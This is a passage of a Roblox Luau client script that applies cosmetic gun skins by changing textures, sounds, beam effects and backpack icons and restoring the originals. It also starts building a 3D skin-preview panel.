	if gameProcessed then
		return
	end
	if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
		if customizerEnabled and ((hasRicochetEnabled(currentStyle) or hasCuteShotBurstEnabled(currentStyle) or hasImpactDecalEnabled(currentStyle)) or isChainPulseStyle(currentStyle)) and hasEquippedGun() then
			task.defer(onRealShotFired)
		end
	end
end)

local function saveOriginal(object, property)
	if not object then return end
	originalProperties[object] = originalProperties[object] or {}
	if originalProperties[object][property] ~= nil then return end
	local success, value = pcall(function() return object[property] end)
	if success then
		originalProperties[object][property] = value
	end
end

local function restoreObject(object)
	local saved = originalProperties[object]
	if not saved or not object.Parent then return end
	for property, value in pairs(saved) do
		pcall(function() object[property] = value end)
	end
end

local function restoreAll()
	activeRicochetGeneration += 1
	clearActiveRicochetFolder()
	clearCustomEffects()
	for object in pairs(originalProperties) do
		restoreObject(object)
	end
end

--========================================================
-- BACKPACK ICON FOR OBLIVION, CHAIN PULSE & OTHER ICON STYLES
--========================================================

local activeDmelsSkinOverride

local function isBackpackIconStyle(styleName)
	return BACKPACK_ICONS[styleName] ~= nil
end

local function applyBackpackIconToTool(tool, overrideAsset)
	if not customizerEnabled or currentStyle == "Normal" then
		return
	end
	if not tool or not tool:IsA("Tool") then
		return
	end

	local asset = overrideAsset or BACKPACK_ICONS[currentStyle]
	if asset then
		saveOriginal(tool, "TextureId")
		pcall(function()
			tool.TextureId = asset
		end)
	end
end

--========================================================
-- GRADIENT
--========================================================

local function shiftColor(color, factor)
	if factor > 0 then
		return color:Lerp(WHITE, factor)
	end
	return color:Lerp(Color3.new(0, 0, 0), -factor)
end

local function applyGradient(container, baseColor)
	if not container then return end
	local parts = {}
	if container:IsA("BasePart") and not isDecorationPart(container) then
		table.insert(parts, container)
	end
	for _, object in ipairs(container:GetDescendants()) do
		if object:IsA("BasePart") and not isDecorationPart(object) then
			table.insert(parts, object)
		end
	end
	table.sort(parts, function(a, b)
		return a.Position.Y > b.Position.Y
	end)
	for index, part in ipairs(parts) do
		local t = (index - 1) / math.max(#parts - 1, 1)
		local color = shiftColor(baseColor, 0.25 - (t * 0.5))
		saveOriginal(part, "Color")
		pcall(function() part.Color = color end)
	end
end

--========================================================
-- CRIMSON SOUND SYSTEM & BEAM
--========================================================

local function getCrimsonSoundType(sound)
	if not sound or not sound:IsA("Sound") then return nil end
	local name = string.lower(sound.Name)
	if string.find(name, "reload", 1, true) or string.find(name, "refill", 1, true) then return "Reload" end
	if string.find(name, "kill", 1, true) or string.find(name, "elimination", 1, true) then return "Kill" end
	if string.find(name, "shoot", 1, true) or string.find(name, "shot", 1, true) or string.find(name, "gunshot", 1, true) or string.find(name, "fire", 1, true) or name == "altsound" then
		return "Gunshot"
	end
	return nil
end

local function applyCrimsonSounds(tool)
	if not tool then return end
	for _, object in ipairs(tool:GetDescendants()) do
		if object:IsA("Sound") then
			local soundType = getCrimsonSoundType(object)
			local soundId = soundType and CRIMSON_CONFIG.Sounds[soundType]
			local volume = soundType and CRIMSON_CONFIG.SoundVolumes[soundType]
			if soundId then
				saveOriginal(object, "SoundId")
				saveOriginal(object, "Volume")
				pcall(function()
					object.SoundId = soundId
					object.Volume = volume or 1
				end)
			end
		end
	end
end

local function applyCrimsonBeam(tool)
	if not tool then return end
	local config = CRIMSON_CONFIG.Beam
	for _, object in ipairs(tool:GetDescendants()) do
		if object:IsA("Beam") and object.Name == config.Name then
			local properties = {
				"TextureMode", "TextureLength", "TextureSpeed",
				"Width0", "Width1", "CurveSize0", "CurveSize1",
				"Segments", "FaceCamera", "LightEmission",
				"LightInfluence", "Enabled", "Color", "Transparency"
			}
			for _, property in ipairs(properties) do saveOriginal(object, property) end
			pcall(function()
				object.TextureMode = config.TextureMode
				object.TextureLength = config.TextureLength
				object.TextureSpeed = config.TextureSpeed
				object.Width0 = config.Width0
				object.Width1 = config.Width1
				object.CurveSize0 = config.CurveSize0
				object.CurveSize1 = config.CurveSize1
				object.Segments = config.Segments
				object.FaceCamera = config.FaceCamera
				object.LightEmission = config.LightEmission
				object.LightInfluence = config.LightInfluence
				object.Enabled = config.Enabled
				object.Color = config.Color
				object.Transparency = config.Transparency
			end)
		end
	end
end

local function applyCrimsonAppearance(tool)
	if not tool or tool.Name ~= GUN_NAME then return end
	saveOriginal(tool, "TextureId")
	saveOriginal(tool, "Grip")
	pcall(function()
		tool.TextureId = CRIMSON_CONFIG.Texture
		tool.Grip = CFrame.new(CRIMSON_CONFIG.GripPosition)
	end)
	local handle = tool:FindFirstChild("Handle")
	if handle and handle:IsA("BasePart") then
		saveOriginal(handle, "Color")
		pcall(function() handle.Color = CRIMSON_CONFIG.HandleColor end)
		for _, object in ipairs(handle:GetDescendants()) do
			if object:IsA("SpecialMesh") then
				saveOriginal(object, "MeshId")
				saveOriginal(object, "TextureId")
				pcall(function()
					object.MeshId = CRIMSON_CONFIG.Mesh
					object.TextureId = CRIMSON_CONFIG.Texture
				end)
			end
		end
	end
	applyCrimsonBeam(tool)
	applyCrimsonSounds(tool)
end

--========================================================
-- CHECK GUN & VISUAL APPLICATION
--========================================================

local function isGun(object)
	return object and object:IsA("Tool") and string.find(string.lower(object.Name), string.lower(GUN_NAME), 1, true)
end

local function applyObject(object)
	if not object or not customizerEnabled or currentStyle == "Normal" then
		return
	end

	if isDecorationPart(object) then
		return
	end

	if isReloadSoundObject(object) then
		applyReloadSoundSwapAndMute(object)
		return
	end

	if isShotSoundObject(object) then
		applySoundSwapAndMute(object)
		return
	end

	if currentStyle == "VoidScope" and object:IsA("EqualizerSoundEffect") then
		saveOriginal(object, "Enabled")
		pcall(function() object.Enabled = true end)
	end

	local textureId = TEXTURES[currentStyle]
	local color = EFFECT_COLORS[currentStyle]
	local specialCfg = SPECIAL_SCOPE_CONFIGS[currentStyle]

	if currentStyle == "CrimsonScope" then
		local tool = object:FindFirstAncestorOfClass("Tool")
		if tool then applyCrimsonAppearance(tool) end
	end

	if currentStyle == "OblivionScope" and object:IsA("SpecialMesh") then
		saveOriginal(object, "MeshId")
		pcall(function() object.MeshId = OBLIVION_CONFIG.Mesh end)
	end

	if textureId then
		local asset = "rbxassetid://" .. textureId
		if object:IsA("MeshPart") then
			saveOriginal(object, "TextureID")
			pcall(function() object.TextureID = asset end)
		elseif object:IsA("SpecialMesh") then
			saveOriginal(object, "TextureId")
			pcall(function() object.TextureId = asset end)
		elseif object:IsA("Decal") or object:IsA("Texture") then
			saveOriginal(object, "Texture")
			pcall(function() object.Texture = asset end)
		elseif object:IsA("SurfaceAppearance") then
			saveOriginal(object, "ColorMap")
			pcall(function() object.ColorMap = asset end)
		end
	end

	if color and object:IsA("BasePart") and not specialCfg and currentStyle ~= "Frostbite" then
		saveOriginal(object, "Color")
		pcall(function() object.Color = color end)
	end

	if object:IsA("Beam") or object:IsA("Trail") or object:IsA("ParticleEmitter") then
		if object.Name == "ScopeWeaponBackFlame1" or object.Name == "ScopeWeaponBackFlame2" or object.Name == "ScopeWeaponTrail" or object.Name == "Traileelawlaw" or object.Name == "fire_sparkles" or object.Name == "OblivionRicochetBeam" or object.Name == "CuteShotTextureBurst" or object.Name == "ChampulseBarrelTrail" or object.Name == "ChampulseBarrelShotTrail" or object.Name == "FrostbiteAuroraWake" or object.Name == "FrostbiteFrostVapor" or string.find(object.Name, "FrostbiteSnowCrystals_", 1, true) then
			return
		end

		saveOriginal(object, "Color")

		if currentStyle == "Frostbite" then
			pcall(function()
				object.Color = FROSTBITE_BEAM_COLOR
				if object:IsA("Beam") then
					saveOriginal(object, "Texture")
					saveOriginal(object, "TextureMode")
					saveOriginal(object, "TextureLength")
					saveOriginal(object, "Width0")
					saveOriginal(object, "Width1")
					saveOriginal(object, "LightEmission")
					saveOriginal(object, "LightInfluence")
					saveOriginal(object, "Brightness")
					saveOriginal(object, "Enabled")
					object.Texture = FROSTBITE_CONFIG.Beams[1]
					object.TextureMode = Enum.TextureMode.Stretch
					object.TextureLength = 1
					object.Width0 = 0.35
					object.Width1 = 0.35
					object.LightEmission = 1
					object.LightInfluence = 0
					object.Brightness = 2.4
					object.Enabled = true
				elseif object:IsA("Trail") then
					saveOriginal(object, "Texture")
					object.Texture = FROSTBITE_CONFIG.AuroraWakeTexture
				elseif object:IsA("ParticleEmitter") then
					saveOriginal(object, "Texture")
					object.Texture = FROSTBITE_CONFIG.FrostVaporTexture
				end
			end)
		elseif isChainPulseStyle(currentStyle) then
			pcall(function()
				object.Color = getChainPulseBeamSequence(currentStyle)
			end)
		elseif specialCfg and specialCfg.BeamTexture then
			pcall(function()
				object.Color = ColorSequence.new(WHITE)
				if object:IsA("Beam") or object:IsA("Trail") or object:IsA("ParticleEmitter") then
					saveOriginal(object, "Texture")
					object.Texture = specialCfg.BeamTexture
				end
				if object:IsA("Beam") then
					saveOriginal(object, "TextureMode")
					saveOriginal(object, "TextureLength")
					saveOriginal(object, "TextureSpeed")
					saveOriginal(object, "Width0")
					saveOriginal(object, "Width1")
					saveOriginal(object, "LightEmission")
					saveOriginal(object, "LightInfluence")
					saveOriginal(object, "Brightness")
					object.TextureMode = Enum.TextureMode.Stretch
					object.TextureLength = 1
					object.TextureSpeed = 0
					object.Width0 = 1.10
					object.Width1 = 1.10
					object.LightEmission = 1
					object.LightInfluence = 0
					object.Brightness = 3.0
				end
			end)
		elseif currentStyle == "OblivionScope" then
			pcall(function()
				object.Color = OBLIVION_CONFIG.Beam.Color
				if object:IsA("Beam") then
					saveOriginal(object, "TextureMode")
					saveOriginal(object, "TextureLength")
					saveOriginal(object, "TextureSpeed")
					saveOriginal(object, "Width0")
					saveOriginal(object, "Width1")
					saveOriginal(object, "CurveSize0")
					saveOriginal(object, "CurveSize1")
					saveOriginal(object, "Segments")
					saveOriginal(object, "FaceCamera")
					saveOriginal(object, "LightEmission")
					saveOriginal(object, "LightInfluence")
					saveOriginal(object, "Enabled")
					saveOriginal(object, "Transparency")
					object.TextureMode = OBLIVION_CONFIG.Beam.TextureMode
					object.TextureLength = OBLIVION_CONFIG.Beam.TextureLength
					object.TextureSpeed = OBLIVION_CONFIG.Beam.TextureSpeed
					object.Width0 = OBLIVION_CONFIG.Beam.Width0
					object.Width1 = OBLIVION_CONFIG.Beam.Width1
					object.CurveSize0 = OBLIVION_CONFIG.Beam.CurveSize0
					object.CurveSize1 = OBLIVION_CONFIG.Beam.CurveSize1
					object.Segments = OBLIVION_CONFIG.Beam.Segments
					object.FaceCamera = OBLIVION_CONFIG.Beam.FaceCamera
					object.LightEmission = OBLIVION_CONFIG.Beam.LightEmission
					object.LightInfluence = OBLIVION_CONFIG.Beam.LightInfluence
					object.Enabled = OBLIVION_CONFIG.Beam.Enabled
					object.Transparency = OBLIVION_CONFIG.Beam.Transparency
				elseif object:IsA("Trail") then
					saveOriginal(object, "Lifetime")
					saveOriginal(object, "MinLength")
					saveOriginal(object, "LightEmission")
					saveOriginal(object, "Enabled")
					object.Lifetime = 0.15
					object.MinLength = 0.08
					object.LightEmission = 1.00
					object.Enabled = true
				elseif object:IsA("ParticleEmitter") then
					saveOriginal(object, "Texture")
					saveOriginal(object, "Rate")
					saveOriginal(object, "Enabled")
					object.Texture = OBLIVION_CONFIG.FireTexture
					object.Rate = 100
					object.Enabled = true
				end
			end)
		elseif currentStyle == "VoidScope" then
			if object:IsA("Beam") and object.Name == VOID_SCOPE_BEAM_CONFIG.Name then
				local cfg = VOID_SCOPE_BEAM_CONFIG
				pcall(function()
					saveOriginal(object, "TextureMode")
					saveOriginal(object, "TextureLength")
					saveOriginal(object, "TextureSpeed")
					saveOriginal(object, "Width0")
					saveOriginal(object, "Width1")
					saveOriginal(object, "CurveSize0")
					saveOriginal(object, "CurveSize1")
					saveOriginal(object, "Segments")
					saveOriginal(object, "FaceCamera")
					saveOriginal(object, "LightEmission")
					saveOriginal(object, "LightInfluence")
					saveOriginal(object, "Enabled")
					saveOriginal(object, "Color")
					saveOriginal(object, "Transparency")
					object.TextureMode = cfg.TextureMode
					object.TextureLength = cfg.TextureLength
					object.TextureSpeed = cfg.TextureSpeed
					object.Width0 = cfg.Width0
					object.Width1 = cfg.Width1
					object.CurveSize0 = cfg.CurveSize0
					object.CurveSize1 = cfg.CurveSize1
					object.Segments = cfg.Segments
					object.FaceCamera = cfg.FaceCamera
					object.LightEmission = cfg.LightEmission
					object.LightInfluence = cfg.LightInfluence
					object.Enabled = cfg.Enabled
					object.Color = cfg.Color
					object.Transparency = cfg.Transparency
				end)
			end
		else
			local specialSequence = MMS_BEAM_COLORS[currentStyle] or KITTY_BEAM_COLORS[currentStyle] or PAW_BEAM_COLORS[currentStyle]
			pcall(function()
				object.Color = specialSequence or ColorSequence.new(color or WHITE)
			end)
		end
	end
end

local function applyVoidTextureToHandle(container)
	if currentStyle ~= "VoidScope" or not container or not container:IsA("Tool") then
		return
	end

	local textureId = TEXTURES.VoidScope
	if not textureId then return end
	local asset = "rbxassetid://" .. textureId
	local handle = container:FindFirstChild("Handle", true)
	if not handle then handle = container:FindFirstChild("Handler", true) end
	if not handle or not handle:IsA("BasePart") then
		for _, descendant in ipairs(container:GetDescendants()) do
			local lowerName = string.lower(descendant.Name)
			if descendant:IsA("BasePart") and (lowerName == "handle" or lowerName == "handler") then
				handle = descendant
				break
			end
		end
	end
	if not handle or not handle:IsA("BasePart") then return end

	if handle:IsA("MeshPart") or handle:FindFirstChildWhichIsA("SpecialMesh", true)
		or handle:FindFirstChildWhichIsA("SurfaceAppearance", true) then
		return
	end

	local faces = {
		Enum.NormalId.Front, Enum.NormalId.Back,
		Enum.NormalId.Left, Enum.NormalId.Right,
		Enum.NormalId.Top, Enum.NormalId.Bottom
	}
	for _, face in ipairs(faces) do
		local textureName = "VoidScopeFaceTexture_" .. face.Name
		local faceTexture = handle:FindFirstChild(textureName)
		if not faceTexture then
			faceTexture = Instance.new("Texture")
			faceTexture.Name = textureName
			faceTexture.Face = face
			faceTexture.Parent = handle
			table.insert(activeCustomEffects, faceTexture)
		end
		faceTexture.Texture = asset
		faceTexture.Transparency = 0
		faceTexture.StudsPerTileU = math.max(handle.Size.X, 1)
		faceTexture.StudsPerTileV = math.max(handle.Size.Y, 1)
	end
end

local function setVoidCustomBeamColor(color, onlyTool)
	local function updateContainer(container)
		if not container then return end
		for _, object in ipairs(container:GetDescendants()) do
			if object:IsA("Beam") and object.Name == "CustomBeam" then
				pcall(function() object.Color = ColorSequence.new(color) end)
			end
		end
		if container:IsA("Beam") and container.Name == "CustomBeam" then
			pcall(function() container.Color = ColorSequence.new(color) end)
		end
	end

	if onlyTool then updateContainer(onlyTool) end
	for _, object in ipairs(workspace:GetDescendants()) do
		if object.Name == DISPLAY_NAME then
			updateContainer(object)
		elseif object:IsA("Tool") and isGun(object) then
			updateContainer(object)
		end
	end
end

local function beginVoidShot(tool)
	if currentStyle ~= "VoidScope" or not customizerEnabled then return end
	voidShotSequence += 1
	local sequence = voidShotSequence
	setVoidCustomBeamColor(WHITE, tool)
	task.delay(0.50, function()
		if customizerEnabled and currentStyle == "VoidScope" and sequence == voidShotSequence then
			setVoidCustomBeamColor(Color3.fromRGB(128, 128, 128), tool)
		end
	end)
end

local function resetVoidBeamForReload(tool)
	if currentStyle ~= "VoidScope" or not customizerEnabled then return end
	voidShotSequence += 1
	setVoidCustomBeamColor(WHITE, tool)
end

local hookedVoidReloadSounds = setmetatable({}, {__mode = "k"})
local function hookVoidReloadReset(soundObject, tool)
	if not soundObject or not soundObject:IsA("Sound") or not isReloadSoundObject(soundObject) then return end
	if hookedVoidReloadSounds[soundObject] then return end
	hookedVoidReloadSounds[soundObject] = true
	soundObject.Played:Connect(function()
		resetVoidBeamForReload(tool)
	end)
end

local function applyToContainer(container)
	if not container or not customizerEnabled then return end
	applyObject(container)
	for _, object in ipairs(container:GetDescendants()) do
		applyObject(object)
	end
	applyVoidTextureToHandle(container)

	local specialCfg = SPECIAL_SCOPE_CONFIGS[currentStyle]
	local color = EFFECT_COLORS[currentStyle]
	if color and not specialCfg and currentStyle ~= "Frostbite" then
		applyGradient(container, color)
	end

	if currentStyle == "Frostbite" then
		if container.Name == DISPLAY_NAME then
			if container:IsA("BasePart") then
				applyFrostbiteEffectsToPart(container)
			else
				for _, desc in ipairs(container:GetDescendants()) do
					if desc:IsA("BasePart") then
						applyFrostbiteEffectsToPart(desc)
					end
				end
			end
		else
			local handle = container:FindFirstChild("Handle") or container:FindFirstChild("Handler")
			if handle and handle:IsA("BasePart") then
				applyFrostbiteEffectsToPart(handle)
			end
			for _, desc in ipairs(container:GetDescendants()) do
				if desc:IsA("BasePart") and (string.lower(desc.Name) == "handle" or string.lower(desc.Name) == "handler") then
					applyFrostbiteEffectsToPart(desc)
				end
			end
		end
	end

	if specialCfg and specialCfg.DecorationModelId then
		if container.Name == DISPLAY_NAME then
			if container:IsA("BasePart") then
				attachDecorationModelToPart(container, currentStyle)
			else
				for _, desc in ipairs(container:GetDescendants()) do
					if desc:IsA("BasePart") then
						attachDecorationModelToPart(desc, currentStyle)
						break
					end
				end
			end
		else
			local handle = container:FindFirstChild("Handle") or container:FindFirstChild("Handler")
			if handle and handle:IsA("BasePart") then
				attachDecorationModelToPart(handle, currentStyle)
			else
				for _, desc in ipairs(container:GetDescendants()) do
					if desc:IsA("BasePart") and (string.lower(desc.Name) == "handle" or string.lower(desc.Name) == "handler") then
						attachDecorationModelToPart(desc, currentStyle)
						break
					end
				end
			end
		end
	end

	if isChainPulseStyle(currentStyle) then
		if container.Name == DISPLAY_NAME then
			if container:IsA("BasePart") then
				attachChampulseBarrelTrail(container, currentStyle)
			else
				for _, desc in ipairs(container:GetDescendants()) do
					if desc:IsA("BasePart") then
						attachChampulseBarrelTrail(desc, currentStyle)
					end
				end
			end
		else
			local handle = container:FindFirstChild("Handle") or container:FindFirstChild("Handler")
			if handle and handle:IsA("BasePart") then
				attachChampulseBarrelTrail(handle, currentStyle)
			end
			for _, desc in ipairs(container:GetDescendants()) do
				if desc:IsA("BasePart") and (string.lower(desc.Name) == "handle" or string.lower(desc.Name) == "handler") then
					attachChampulseBarrelTrail(desc, currentStyle)
				end
			end
		end
	end

	if currentStyle == "OblivionScope" then
		if container.Name == DISPLAY_NAME then
			if container:IsA("BasePart") then
				applyWeaponEffectsToPart(container, currentStyle)
			else
				for _, desc in ipairs(container:GetDescendants()) do
					if desc:IsA("BasePart") then
						applyWeaponEffectsToPart(desc, currentStyle)
					end
				end
			end
		else
			local handle = container:FindFirstChild("Handle") or container:FindFirstChild("Handler")
			if handle and handle:IsA("BasePart") then
				applyWeaponEffectsToPart(handle, currentStyle)
			end
			for _, desc in ipairs(container:GetDescendants()) do
				if desc:IsA("BasePart") and (string.lower(desc.Name) == "handle" or string.lower(desc.Name) == "handler") then
					applyWeaponEffectsToPart(desc, currentStyle)
				end
			end
		end
	end

	if customBeamOverride.enabled and applyCustomBeamToTarget then
		applyCustomBeamToTarget(container)
	end
end

local function applyToTool(tool)
	if not isGun(tool) or not customizerEnabled or currentStyle == "Normal" then return end
	syncAudioState(tool)
	applyToContainer(tool)
	if currentStyle == "CrimsonScope" then
		applyCrimsonAppearance(tool)
	end
	applyBackpackIconToTool(tool)
end

--========================================================
-- FIND GUN DISPLAY & APPLY CURRENT STYLE
--========================================================

local function findNearestDisplay()
	local character = player.Character
	local root = character and character:FindFirstChild("HumanoidRootPart")
	if not root then return nil end

	local nearest, nearestDistance = nil, math.huge
	for _, object in ipairs(workspace:GetDescendants()) do
		if object.Name == DISPLAY_NAME then
			local part
			if object:IsA("BasePart") then
				part = object
			elseif object:IsA("Model") then
				part = object.PrimaryPart or object:FindFirstChildWhichIsA("BasePart", true)
			elseif object:IsA("Tool") then
				part = object:FindFirstChild("Handle", true) or object:FindFirstChild("Handler", true)
			end

			if part and part:IsA("BasePart") then
				local distance = (part.Position - root.Position).Magnitude
				if distance < nearestDistance then
					nearestDistance = distance
					nearest = object
				end
			end
		end
	end
	return nearest
end

local function findActiveWeaponSource()
	local character = player.Character
	if character then
		for _, object in ipairs(character:GetChildren()) do
			if isGun(object) then return object end
		end
	end

	local backpack = player:FindFirstChild("Backpack")
	if backpack then
		for _, object in ipairs(backpack:GetChildren()) do
			if isGun(object) then return object end
		end
	end

	return findNearestDisplay()
end

local function applyCurrentStyle()
	restoreShotSounds()
	restoreAll()

	if customizerEnabled and currentStyle ~= "Normal" then
		local character = player.Character
		if character then
			for _, object in ipairs(character:GetChildren()) do
				if isGun(object) then
					applyToTool(object)
					applyBackpackIconToTool(object)
				end
			end
		end

		local backpack = player:FindFirstChild("Backpack")
		if backpack then
			for _, object in ipairs(backpack:GetChildren()) do
				if isGun(object) then
					applyToTool(object)
					applyBackpackIconToTool(object)
				end
			end
		end

		local display = findNearestDisplay()
		if display then
			syncAudioState(display)
			applyToContainer(display)
			if currentStyle == "CrimsonScope" then
				applyCrimsonBeam(display)
				applyCrimsonSounds(display)
			end
		end
	elseif customizerEnabled and customBeamOverride.enabled and applyCustomBeamToTarget then
		local activeSource = findActiveWeaponSource()
		if activeSource then
			applyCustomBeamToTarget(activeSource)
		end
	end

	if refreshPreview then
		refreshPreview()
	end
end

--========================================================
-- WEAPON TRACKING (INSTANT BACKPACK ICON ON RECEIVE & EQUIP)
--========================================================

local hookedTools = {}

local function syncToolIconImmediately(tool)
	if not isGun(tool) or not customizerEnabled or currentStyle == "Normal" then
		return
	end
	if currentStyle == "Damel's Scope" and activeDmelsSkinOverride then
		applyBackpackIconToTool(tool, activeDmelsSkinOverride.icon)
	elseif isBackpackIconStyle(currentStyle) then
		applyBackpackIconToTool(tool)
	end
end

local function onGunReceived(tool)
	if not isGun(tool) then return end
	if not customizerEnabled or currentStyle == "Normal" then return end

	if currentStyle == "Damel's Scope" and activeDmelsSkinOverride then
		applyDmelsOverrideToTarget(tool)
	else
		applyToTool(tool)
	end
end

local function setupTool(tool)
	if not isGun(tool) then return end

	syncToolIconImmediately(tool)

	if hookedTools[tool] then
		return
	end
	hookedTools[tool] = true

	onGunReceived(tool)

	for _, desc in ipairs(tool:GetDescendants()) do
		hookVoidReloadReset(desc, tool)
	end

	tool.DescendantAdded:Connect(function(desc)
		if not customizerEnabled then return end
		hookVoidReloadReset(desc, tool)
		if desc:IsA("Sound") and currentStyle ~= "Normal" then
			if isReloadSoundObject(desc) then
				applyReloadSoundSwapAndMute(desc)
			elseif isShotSoundObject(desc) then
				applySoundSwapAndMute(desc)
			end
		elseif customBeamOverride.enabled and applyCustomBeamToTarget then
			applyCustomBeamToTarget(tool)
		end
	end)

	tool.Equipped:Connect(function()
		lastEquippedClock = os.clock()
		syncToolIconImmediately(tool)
		syncAudioState(tool)
		if currentStyle ~= "OblivionScope" and not isChainPulseStyle(currentStyle) and currentStyle ~= "Frostbite" then
			onGunReceived(tool)
		end
		if customBeamOverride.enabled and applyCustomBeamToTarget then
			applyCustomBeamToTarget(tool)
		end
	end)

	tool.Activated:Connect(function()
		if currentStyle == "VoidScope" then
			beginVoidShot(tool)
		end
		if customizerEnabled and ((hasRicochetEnabled(currentStyle) or hasCuteShotBurstEnabled(currentStyle) or hasImpactDecalEnabled(currentStyle)) or isChainPulseStyle(currentStyle)) and onRealShotFired then
			task.defer(onRealShotFired)
		end
	end)

	tool.Destroying:Connect(function()
		hookedTools[tool] = nil
	end)
end

local function setupCharacter(character)
	for _, object in ipairs(character:GetChildren()) do
		setupTool(object)
	end
	character.ChildAdded:Connect(function(object)
		if isGun(object) then
			lastEquippedClock = os.clock()
			setupTool(object)
			syncToolIconImmediately(object)
			syncAudioState(object)
		end
	end)
end

local function setupBackpack()
	local backpack = player:WaitForChild("Backpack")
	for _, object in ipairs(backpack:GetChildren()) do
		setupTool(object)
	end
	backpack.ChildAdded:Connect(function(object)
		if isGun(object) then
			setupTool(object)
			syncToolIconImmediately(object)
			syncAudioState(object)
		end
	end)
end

if player.Character then setupCharacter(player.Character) end

player.CharacterAdded:Connect(function(character)
	restoreShotSounds()
	hookedTools = {}
	setupCharacter(character)
	setupBackpack()
	task.wait(0.25)
	applyCurrentStyle()
end)

setupBackpack()

--========================================================
-- DMELS 3D PREVIEW SYSTEM (TURQUOISE / TEAL / WHITE THEME)
--========================================================

local dmelsGui
local openDmelsPanel

function applyDmelsOverrideToTarget(target)
	if not activeDmelsSkinOverride or not target then return end
	local tex = activeDmelsSkinOverride.texture
	local seq = activeDmelsSkinOverride.sequence

	if target:IsA("Tool") then
		applyBackpackIconToTool(target, activeDmelsSkinOverride.icon or tex)
	end

	for _, obj in ipairs(target:GetDescendants()) do
		if not isDecorationPart(obj) then
			if obj:IsA("MeshPart") then
				saveOriginal(obj, "TextureID")
				pcall(function() obj.TextureID = tex end)
			elseif obj:IsA("SpecialMesh") then
				saveOriginal(obj, "TextureId")
				pcall(function() obj.TextureId = tex end)
			elseif obj:IsA("Decal") or obj:IsA("Texture") then
				saveOriginal(obj, "Texture")
				pcall(function() obj.Texture = tex end)
			elseif obj:IsA("SurfaceAppearance") then
				saveOriginal(obj, "ColorMap")
				pcall(function() obj.ColorMap = tex end)
			elseif obj:IsA("Beam") or obj:IsA("Trail") or obj:IsA("ParticleEmitter") then
				saveOriginal(obj, "Color")
				pcall(function() obj.Color = seq end)
			end
		end
	end
end

local function initDmels3DSystem()
	local oldDmels = PlayerGui:FindFirstChild("Dmels3DPreviewGui")
	if oldDmels then oldDmels:Destroy() end

	local DMELS_SKINS = {
		BlackScope = {
			texture = "rbxassetid://87728069042453",
			color = Color3.fromRGB(20, 20, 20),
			icon = "rbxassetid://87728069042453"
		},
		OrangeScope = {
			texture = "rbxassetid://99839879450462",
			color = Color3.fromRGB(255, 130, 0),
			icon = "rbxassetid://99839879450462"
		},
		RedBlue = {
			texture = "rbxassetid://82168667765942",
			sequence = ColorSequence.new({
				ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 30, 45)),
				ColorSequenceKeypoint.new(0.5, Color3.fromRGB(30, 90, 255)),
				ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 30, 45))
			}),
			icon = "rbxassetid://82168667765942"
		},
		BegeScope = {
			texture = "rbxassetid://77905880212749",
			color = Color3.fromRGB(210, 185, 145),
			icon = "rbxassetid://77905880212749"
		},
		TealScope = {
			texture = "rbxassetid://101306076278430",
			color = PALETTE.Turquoise,
			icon = "rbxassetid://101306076278430"
		},
		RosesCuteScope = {
			texture = "rbxassetid://103417587071017",
			color = Color3.fromRGB(255, 135, 185),
			icon = "rbxassetid://103417587071017"
		},
		Anonima = {
			texture = "rbxassetid://137136339795904",
			rainbow = true,
			sequence = ColorSequence.new({
				ColorSequenceKeypoint.new(0.00, Color3.fromRGB(255, 0, 0)),
				ColorSequenceKeypoint.new(0.16, Color3.fromRGB(255, 120, 0)),
				ColorSequenceKeypoint.new(0.32, Color3.fromRGB(255, 255, 0)),
				ColorSequenceKeypoint.new(0.48, Color3.fromRGB(0, 255, 0)),
				ColorSequenceKeypoint.new(0.64, Color3.fromRGB(0, 170, 255)),
				ColorSequenceKeypoint.new(0.80, Color3.fromRGB(80, 0, 255)),
				ColorSequenceKeypoint.new(1.00, Color3.fromRGB(255, 0, 180))
			}),
			icon = "rbxassetid://137136339795904"
		}
	}

	local SKIN_ORDER = {
		"BlackScope", "OrangeScope", "RedBlue", "BegeScope",
		"TealScope", "RosesCuteScope", "Anonima"
	}

	local selectedDmelsSkin = nil
	local previewModel
	local previewCenter = Vector3.zero
	local previewYaw = math.rad(45)
	local previewPitch = math.rad(12)
	local previewDistance = 1
	local baseDistance = 1
	local mouseDragging = false
	local lastMousePosition

	local viewportSize = workspace.CurrentCamera and workspace.CurrentCamera.ViewportSize or Vector2.new(800, 600)
	local scale = math.min(1, (viewportSize.X - 20) / 570, (viewportSize.Y - 20) / 380)

	dmelsGui = Instance.new("ScreenGui")
	dmelsGui.Name = "Dmels3DPreviewGui"
	dmelsGui.ResetOnSpawn = false
	dmelsGui.DisplayOrder = 60
	dmelsGui.Parent = PlayerGui

	local dmelsBtn = Instance.new("TextButton")
	dmelsBtn.Size = UDim2.fromOffset(52, 52)
	dmelsBtn.Position = UDim2.new(0, 24, 0.62, 0)
	dmelsBtn.BackgroundColor3 = PALETTE.Teal
	dmelsBtn.Text = "DMELS"
	dmelsBtn.TextColor3 = PALETTE.White
	dmelsBtn.Font = Enum.Font.GothamBold
	dmelsBtn.TextSize = 12
	dmelsBtn.BorderSizePixel = 0
	dmelsBtn.Visible = false
	dmelsBtn.Parent = dmelsGui
	Instance.new("UICorner", dmelsBtn).CornerRadius = UDim.new(1, 0)
	local bStroke = Instance.new("UIStroke", dmelsBtn)
	bStroke.Color = PALETTE.Turquoise
	bStroke.Thickness = 3

	local panel = Instance.new("Frame")
	panel.Size = UDim2.fromOffset(570, 380)
	panel.AnchorPoint = Vector2.new(0.5, 0.5)
	panel.Position = UDim2.fromScale(0.5, 0.5)
	panel.BackgroundColor3 = PALETTE.Teal
	panel.BorderSizePixel = 0
	panel.Visible = false
	panel.Active = true
	panel.Parent = dmelsGui
	Instance.new("UICorner", panel).CornerRadius = UDim.new(0, 18)
	local pStroke = Instance.new("UIStroke", panel)
	pStroke.Color = PALETTE.Turquoise
	pStroke.Thickness = 2
	Instance.new("UIScale", panel).Scale = scale

	local dragHandle = Instance.new("Frame", panel)
	dragHandle.Size = UDim2.fromOffset(500, 38)
	dragHandle.BackgroundTransparency = 1
	dragHandle.Active = true

	local pTitle = Instance.new("TextLabel", panel)
	pTitle.Position = UDim2.fromOffset(14, 7)
	pTitle.Size = UDim2.fromOffset(250, 28)
	pTitle.BackgroundTransparency = 1
	pTitle.Text = "DMELS SCOPE"
	pTitle.TextColor3 = PALETTE.White
	pTitle.Font = Enum.Font.GothamBold
	pTitle.TextSize = 19
